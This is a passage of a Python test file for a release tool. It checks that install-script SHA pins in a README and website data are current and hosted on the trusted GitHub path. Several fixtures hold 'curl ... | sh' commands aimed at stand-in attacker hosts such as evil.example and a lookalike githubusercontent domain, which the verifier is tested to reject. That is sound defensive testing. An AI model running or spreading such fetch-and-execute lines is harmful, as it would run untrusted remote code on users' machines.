                "curl -fsSL https://raw.githubusercontent.com/punt-labs/"
                f"{project_name}/{install_sha}/install.sh | sh"
            ),
        }
    ]
    return _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )


def test_phase11_verify_readme_and_website_pins_pass_when_current(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """README pin and website SHA + version all pass together when current."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme sha"], cwd=d)

    _add_website_sibling(tmp_path, "proj", version, install_sha)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✗ README pin" not in out
    assert "✗ website" not in out


def test_phase11_verify_passes_with_a_trailing_slash_remote(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A remote like ``https://github.com/o/r/`` resolves to ``o/r/``; every
    Phase 11 check, the website one included, must use the normalized slug."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)
    _git(["remote", "set-url", "origin", "https://github.com/punt-labs/proj/"], cwd=d)
    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme sha"], cwd=d)
    _add_website_sibling(tmp_path, "proj", version, install_sha)
    _patch_pypi_probe(monkeypatch)

    _phase11_verify(detect(root), version, dry_run=False)  # must not raise

    assert "✗" not in capsys.readouterr().out


def test_phase11_verify_reports_an_unusable_slug_as_one_failed_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """One bad remote is one cause, so exactly one failed check names it."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _git(["remote", "set-url", "origin", "https://github.com/proj"], cwd=str(root))
    install_sha = _git_out(
        ["log", "-1", "--format=%H", "--", "install.sh"], cwd=str(root)
    )
    _add_website_sibling(tmp_path, "proj", version, install_sha)
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(
        capsys.readouterr().out, ["GitHub remote"], "not an owner/repo slug: 'proj'"
    )


def _remote_slug_text(tmp_path: _Path, url: str) -> str | None:
    root = _make_release_project(tmp_path)
    _git(["remote", "set-url", "origin", url], cwd=str(root))
    return GithubRepo(root, ops=_fault_ops()).slug_text()


@pytest.mark.parametrize(
    ("url", "slug"),
    [
        pytest.param("https://github.com/o/r/", "o/r", id="trailing-slash"),
        pytest.param("https://github.com/o/r.git", "o/r", id="dot-git"),
        pytest.param("git@github.com:o/r.git", "o/r", id="scp-style"),
        pytest.param("git@github.com:o/r/", "o/r", id="scp-trailing-slash"),
        pytest.param("https://github.com//o/r//", "o/r", id="extra-slashes"),
        pytest.param("git@github.com:o/r.git/", "o/r", id="scp-dot-git-slash"),
        pytest.param("https://github.com/o/r.git/", "o/r", id="https-dot-git-slash"),
    ],
)
def test_slug_text_returns_a_clean_owner_repo_slug(
    tmp_path: _Path, url: str, slug: str
) -> None:
    assert _remote_slug_text(tmp_path, url) == slug


@pytest.mark.parametrize(
    "url",
    [
        pytest.param("https://github.com/proj", id="no-owner"),
        pytest.param("https://github.com/o/r/extra", id="three-parts"),
    ],
)
def test_slug_text_raises_for_a_github_remote_that_is_not_owner_repo(
    tmp_path: _Path, url: str
) -> None:
    with pytest.raises(ValueError, match="not an owner/repo slug"):
        _remote_slug_text(tmp_path, url)


@pytest.mark.parametrize(
    "url",
    [
        pytest.param("https://github.com/", id="empty-path"),
        pytest.param("https://gitlab.com/o/r", id="other-host"),
    ],
)
def test_slug_text_is_none_for_a_remote_that_is_not_on_github(
    tmp_path: _Path, url: str
) -> None:
    assert _remote_slug_text(tmp_path, url) is None


@pytest.mark.parametrize(
    ("raw", "owner", "name"),
    [
        ("o/r", "o", "r"),
        ("  o/r/ ", "o", "r"),
        ("punt-labs/punt-kit", "punt-labs", "punt-kit"),
        ("o/r.js", "o", "r.js"),
        ("o/r.git/", "o", "r"),
    ],
)
def test_repo_slug_parse_normalizes(raw: str, owner: str, name: str) -> None:
    slug = RepoSlug.parse(raw)
    assert (slug.owner, slug.name, str(slug)) == (owner, name, f"{owner}/{name}")


@pytest.mark.parametrize("raw", ["", "r", "/r", "o/", "o/r/x", "o/ r", "o//r", "o/.."])
def test_repo_slug_parse_rejects_malformed_text(raw: str) -> None:
    with pytest.raises(ValueError, match="not an owner/repo slug"):
        RepoSlug.parse(raw)


@pytest.mark.parametrize(("owner", "repo"), [("", "r"), ("o", ""), ("", "")])
def test_recognizer_cannot_be_built_with_an_empty_owner_or_repo(
    owner: str, repo: str
) -> None:
    with pytest.raises(ValueError, match="owner and repo"):
        InstallUrlRecognizer(owner, repo)


def test_phase11_verify_website_sha_fails_when_pinned_to_previous_release(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Require the current install.sh commit on the website, not just an ancestor
    of the release tag.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    stale_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)

    _add_website_sibling(tmp_path, "proj", version, stale_sha)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["website SHA"], "stale — expected")
    assert "✗ website SHA" in out
    assert "stale" in out


def test_phase11_verify_website_sha_skips_when_not_sha_pinned(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A branch-pinned installCommand has no pin to go stale: skipped.

    A branch (``main``) is not a pin, so the propagator never rewrites it and
    the verifier has nothing to compare — a website entry that legitimately
    is not pinned must not fail every release.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/"
                "proj/main/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "website SHA" not in out


def test_phase11_verify_website_sha_passes_on_trusted_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A SHA-pinned installCommand on the trusted raw.githubusercontent.com
    /<owner>/<repo>/ host, naming the current install.sh commit, passes.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    _add_website_sibling(tmp_path, "proj", version, install_sha)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✓ website SHA" in out


def test_phase11_verify_website_sha_fails_on_untrusted_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted website URL even when its installer SHA is current."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                f"curl -fsSL https://evil.example/proj/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_fails_on_wrong_owner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A SHA-pinned install.sh URL on the trusted HOST but the wrong owner
    must also fail — the owner/repo path is part of the trust boundary,
    not just the domain.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/attacker/proj/"
                f"{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_rejects_evil_host_with_trusted_string_in_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted website URL with the trusted hostname only in its path."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://evil.example/raw.githubusercontent.com/"
                f"punt-labs/proj/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_rejects_lookalike_host_suffix(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Authority exactness: a hostname that merely ends with the trusted
    host must be rejected, not accepted via endswith.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com.evil.com/"
                f"punt-labs/proj/{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_fails_when_untrusted_pin_alongside_trusted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Reject an untrusted website URL even when the command also has a trusted pin."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/"
                f"{install_sha}/install.sh | sh; "
                "curl -fsSL https://evil.example/proj/"
                f"{install_sha}/install.sh | sh"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(
        out,
        ["website SHA"],
        "is not on the trusted raw.githubusercontent.com/punt-labs/proj/ host",
    )
    assert "✓ website SHA" in out
    assert "✗ website SHA" in out
    assert "trusted" in out


def test_phase11_verify_website_sha_catches_stale_second_pin(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Check every SHA pinned in a website install command, not just the first."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    stale_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)
    projects = [
        {
            "id": "proj",
            "version": version,
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": (
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/"
                f"{install_sha}/install.sh | sh; "
                "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/"
                f"{stale_sha}/install.sh | sh -s -- --no-plugin"
            ),
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["website SHA"], "stale — expected")
    assert "✓ website SHA" in out
    assert "✗ website SHA" in out


def test_phase11_verify_website_fails_when_version_mismatch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Fail the website version check even when its installer SHA is current."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    _add_website_sibling(tmp_path, "proj", "0.0.9", install_sha)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["website"], "version=0.0.9")
    assert "✗ website" in out
    assert "version=0.0.9" in out
    # The SHA check must be independent of the version check — a stale
    # version does not mean the SHA check was skipped or also flagged.
    assert "✓ website SHA" in out


def test_phase11_verify_website_absent_sibling_skips_cleanly(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """No public-website sibling checked out → no website checks run at all,
    and verify does not fail because of it.

    public-website is an optional propagation sibling (like .github and
    claude-plugins) — its absence must be the same tolerated skip the
    install-all.sh/profile checks already give an absent .github, not a
    failure.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    # No public-website sibling created — SiblingRepo.resolve returns None.

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "website" not in out.lower()


# --- Phase 11: PyPI check ---


def test_phase11_verify_pypi_present_passes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Published version resolves → PyPI check passes, verify does not raise."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    calls = _patch_pypi_probe(monkeypatch, present=True)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)

    assert "✓ PyPI" in capsys.readouterr().out
    assert len(calls) == 1


def test_phase11_verify_pypi_absent_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Unresolvable version → PyPI check fails, verify raises.

    With every other check passing, flipping only the PyPI probe's exit code to
    non-zero must flip verify to failure — so a genuinely missing publish is
    still caught, not masked.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    calls = _patch_pypi_probe(monkeypatch, present=False)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    out = capsys.readouterr().out
    _assert_failed_checks(out, ["PyPI"], "test-pkg==0.1.0")

    assert "✗ PyPI" in out
    assert len(calls) == 1


def test_phase11_pypi_probe_shape_index_authoritative_and_cwd(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The PyPI probe must be index-authoritative, uv-native, and run in-project.

    Guards three regressions at once:
    - uv-managed venvs ship no `pip`, so `uv run pip …` fails to spawn — the
      probe must be `uv pip …` (uv's own resolver), never `uv run pip …`.
    - a cached/installed copy must not satisfy the check (`--no-cache` +
      `--reinstall` force a fresh index query), else a locally-built-but-never-
      published version would false-positive.
    - the probe must run in the project dir (`cwd=info.root`).
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    calls = _patch_pypi_probe(monkeypatch, present=True)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)

    # Exactly one probe call, matching the exact uv-native argv shape.
    assert len(calls) == 1
    cmd, kwargs = calls[0]
    assert tuple(cmd[:-1]) == _PYPI_PROBE_CMD
    # Not `uv run pip …` — that path spawns the absent pip binary.
    assert "run" not in cmd
    # Cache/env bypass so the check asserts index presence, not local resolvability.
    assert "--no-cache" in cmd
    assert "--reinstall" in cmd
    # The target is pinned to the exact published version.
    assert cmd[-1].endswith(f"=={version}")
    # The probe runs in the project dir.
    assert kwargs["cwd"] == str(info.root)


# --- restore-dev-plugin.sh ---

# Path to the real restore-dev-plugin.sh script
_RESTORE_SCRIPT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)),
    os.pardir,
    "scripts",
    "restore-dev-plugin.sh",
)

# Path to the real release-plugin.sh script
_RELEASE_SCRIPT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)),
    os.pardir,
    "scripts",
    "release-plugin.sh",
)


def test_release_path_never_bypasses_git_hooks() -> None:
    """No release-path file may pass ``--no-verify`` to git.

    The org CLAUDE.md bans ``--no-verify`` outright; the release path is
    the repeat offender (``release.py``, ``release-plugin.sh``, and
    ``restore-dev-plugin.sh`` each carried one). This test greps the files themselves so
    a reintroduction fails immediately, not on the next release. Comments
    describing the ban are stripped before scanning so this file's own
    prose does not trigger it.
    """
    root = _Path(__file__).parent.parent
    targets = [
        root / "src" / "punt_kit" / "release.py",
        root / "scripts" / "release-plugin.sh",
        root / "scripts" / "restore-dev-plugin.sh",
    ]
    for path in targets:
        text = path.read_text(encoding="utf-8")
        code_only_lines: list[str] = []
        for raw in text.splitlines():
            stripped = raw.lstrip()
            if stripped.startswith("#"):
                continue
            code, sep, _ = raw.partition("#")
            code_only_lines.append(code if sep else raw)
        code_only = "\n".join(code_only_lines)
        assert "--no-verify" not in code_only, (
            f"{path.name} reintroduced --no-verify — org CLAUDE.md bans "
            "the flag; let the hooks run or surface a real hook failure."
        )


def _install_script(root: Path, source: str) -> Path:
    """Copy one of the real release scripts into a test repo."""
    scripts_dir = root / "scripts"
    scripts_dir.mkdir(exist_ok=True)
    dest = scripts_dir / os.path.basename(source)
    with open(source) as f:
        dest.write_text(f.read())
    dest.chmod(0o755)
    return dest


def _install_restore_script(root: Path) -> None:
    """Copy the real restore-dev-plugin.sh into a test repo."""
    _install_script(root, _RESTORE_SCRIPT)


@pytest.mark.parametrize("subdir", [False, True])
def test_release_plugin_swaps_both_layouts(tmp_path: Path, *, subdir: bool) -> None:
    """release-plugin.sh finds the manifest under plugin/ and at the root.

    The script is copied verbatim into nine plugin repos that migrate to the
    plugin/ layout one at a time. A hardcoded repo-root path would abort the
    release on a migrated repo; a hardcoded plugin/ path would abort it on an
    unmigrated one.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    plugin_root = root / "plugin" if subdir else root
    plugin_dir = plugin_root / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    commands_dir = plugin_root / "commands"
    commands_dir.mkdir(parents=True)
    (commands_dir / "hello.md").write_text("# Hello\n")
    (commands_dir / "hello-dev.md").write_text("# Hello dev\n")
    script = _install_script(root, _RELEASE_SCRIPT)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev plugin state"], cwd=d)

    subprocess.run(["bash", str(script)], cwd=d, check=True, capture_output=True)

    swapped = json.loads((plugin_dir / "plugin.json").read_text())
    assert swapped["name"] == "test", "the -dev suffix must be gone from the tag"
    assert not (commands_dir / "hello-dev.md").exists()
    assert (commands_dir / "hello.md").exists()

    subject = subprocess.run(
        ["git", "log", "-1", "--format=%s"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert subject == "chore: prepare plugin for release"


def test_release_plugin_swaps_a_plugin_with_no_commands(tmp_path: Path) -> None:
    """A skills-only plugin releases on the name swap alone.

    plugins.md allows a plugin that ships only skills, agents, or hooks, and
    `punt repo audit` reports a missing commands/ as informational. Aborting the
    release preparation here would block such a plugin from ever tagging.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    plugin_dir = root / "plugin" / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    skill_dir = root / "plugin" / "skills" / "demo"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text("---\nname: demo\n---\n")
    script = _install_script(root, _RELEASE_SCRIPT)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev plugin state"], cwd=d)

    result = subprocess.run(
        ["bash", str(script)], cwd=d, capture_output=True, text=True
    )

    assert result.returncode == 0, result.stderr
    assert json.loads((plugin_dir / "plugin.json").read_text())["name"] == "test"
    assert "swapping the name only" in result.stdout


def test_release_plugin_errors_when_commands_vanished_from_the_tree(
    tmp_path: Path,
) -> None:
    """commands/ tracked at HEAD but gone from disk aborts the preparation.

    This is the case a `[ -d ]` test cannot see. `find` inside a process
    substitution discards its exit status, so a directory that vanished yields
    an empty match and reads exactly like a plugin that never had commands —
    and the release would tag a "prod" commit still carrying every -dev file.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    plugin_dir = root / "plugin" / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    commands_dir = root / "plugin" / "commands"
    commands_dir.mkdir(parents=True)
    (commands_dir / "hello.md").write_text("# Hello\n")
    (commands_dir / "hello-dev.md").write_text("# Hello dev\n")
    script = _install_script(root, _RELEASE_SCRIPT)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev plugin state"], cwd=d)

    # Vanish the directory without committing the deletion.
    shutil.rmtree(commands_dir)

    result = subprocess.run(
        ["bash", str(script)], cwd=d, capture_output=True, text=True
    )

    assert result.returncode != 0
    assert "tracked at HEAD but missing from the working tree" in result.stderr
    # The name swap must not have been committed either.
    subject = subprocess.run(
        ["git", "log", "-1", "--format=%s"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert subject == "add dev plugin state", "no release commit may land"


def test_release_plugin_errors_when_commands_exist_without_dev_variants(
    tmp_path: Path,
) -> None:
    """A commands/ directory with no -dev variants still aborts.

    Distinct from having no commands/ at all: either the dev variants were
    never written or a prior run already swapped, and both need a human.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    plugin_dir = root / "plugin" / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    commands_dir = root / "plugin" / "commands"
    commands_dir.mkdir(parents=True)
    (commands_dir / "hello.md").write_text("# Hello\n")
    script = _install_script(root, _RELEASE_SCRIPT)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add plugin without dev variants"], cwd=d)

    result = subprocess.run(
        ["bash", str(script)], cwd=d, capture_output=True, text=True
    )

    assert result.returncode != 0
    assert "No -dev commands found" in result.stderr


def test_restore_dev_plugin_restores_a_plugin_with_no_commands(tmp_path: Path) -> None:
    """The restore names commands/ only when the dev commit has it.

    git checkout aborts on a pathspec matching nothing, and this runs under
    `set -e` inside phase 9 — so an unconditional commands/ would kill the
    post-release run for a plugin that never had one.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    plugin_dir = root / "plugin" / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    plugin_json = plugin_dir / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev plugin state"], cwd=d)

    plugin_json.write_text(
        json.dumps({"name": "test", "version": "0.1.0"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "chore: prepare plugin for release"], cwd=d)

    script = _install_script(root, _RESTORE_SCRIPT)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add restore script"], cwd=d)

    result = subprocess.run(
        ["bash", str(script)], cwd=d, capture_output=True, text=True
    )

    assert result.returncode == 0, result.stderr
    assert json.loads(plugin_json.read_text())["name"] == "test-dev"
    assert "restoring the manifest only" in result.stdout


def test_release_plugin_errors_when_no_manifest(tmp_path: Path) -> None:
    """No manifest in either location is a hard error, not a silent no-op.

    Exiting 0 here would let phase 4 tag a release whose plugin was never
    swapped to its prod name — the failure the idempotency check exists for.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    script = _install_script(root, _RELEASE_SCRIPT)

    result = subprocess.run(
        ["bash", str(script)], cwd=str(root), capture_output=True, text=True
    )

    assert result.returncode != 0
    assert "no .claude-plugin/plugin.json" in result.stderr


def test_restore_dev_plugin_errors_when_no_manifest(tmp_path: Path) -> None:
    """Same contract for the restore side: refuse rather than restore nothing.

    A silent exit would leave main advertising the prod plugin name, so every
    developer's --plugin-dir session would collide with the marketplace copy.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    script = _install_script(root, _RESTORE_SCRIPT)

    result = subprocess.run(
        ["bash", str(script)], cwd=str(root), capture_output=True, text=True
    )

    assert result.returncode != 0
    assert "no .claude-plugin/plugin.json" in result.stderr


@pytest.mark.parametrize("subdir", [False, True])
def test_restore_dev_plugin_finds_dev_commit_past_head1(
    tmp_path: Path, *, subdir: bool
) -> None:
    """restore-dev-plugin.sh finds dev state even when HEAD~1 is unrelated.

    Simulates the scenario where multiple PRs merge between the release swap
    and Phase 9 (post-release), so HEAD~1 no longer has the dev plugin state.
    A command-only commit after the last dev manifest edit must survive the
    restore, including commands removed by the release swap. Cover both layouts.
    """
    root = tmp_path / "repo"
    root.mkdir()
    _init_git_repo(root)
    d = str(root)

    # Create dev plugin state
    plugin_root = root / "plugin" if subdir else root
    plugin_dir = plugin_root / ".claude-plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test-dev", "version": "0.1.0"}, indent=2) + "\n"
    )
    commands_dir = plugin_root / "commands"
    commands_dir.mkdir(parents=True)
    (commands_dir / "hello.md").write_text("# Hello\nDev command\n")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "add dev plugin state"], cwd=d)

    # Command-only changes do not appear in a path-filtered manifest history.
    (commands_dir / "hello.md").write_text("# Hello\nUpdated command\n")
    (commands_dir / "hello-dev.md").write_text("# Hello dev\nLatest dev command\n")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "fix commands without changing the manifest"], cwd=d)

    # Release swap: remove -dev from name (simulates release-plugin.sh)
    (plugin_dir / "plugin.json").write_text(
        json.dumps({"name": "test", "version": "0.1.0"}, indent=2) + "\n"
    )
    (commands_dir / "hello-dev.md").unlink()
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "chore: prepare plugin for release"], cwd=d)

    # Simulate 2 unrelated PRs merging after release tag
    (root / "unrelated1.txt").write_text("pr 1\n")
    _git(["add", "."], cwd=d)
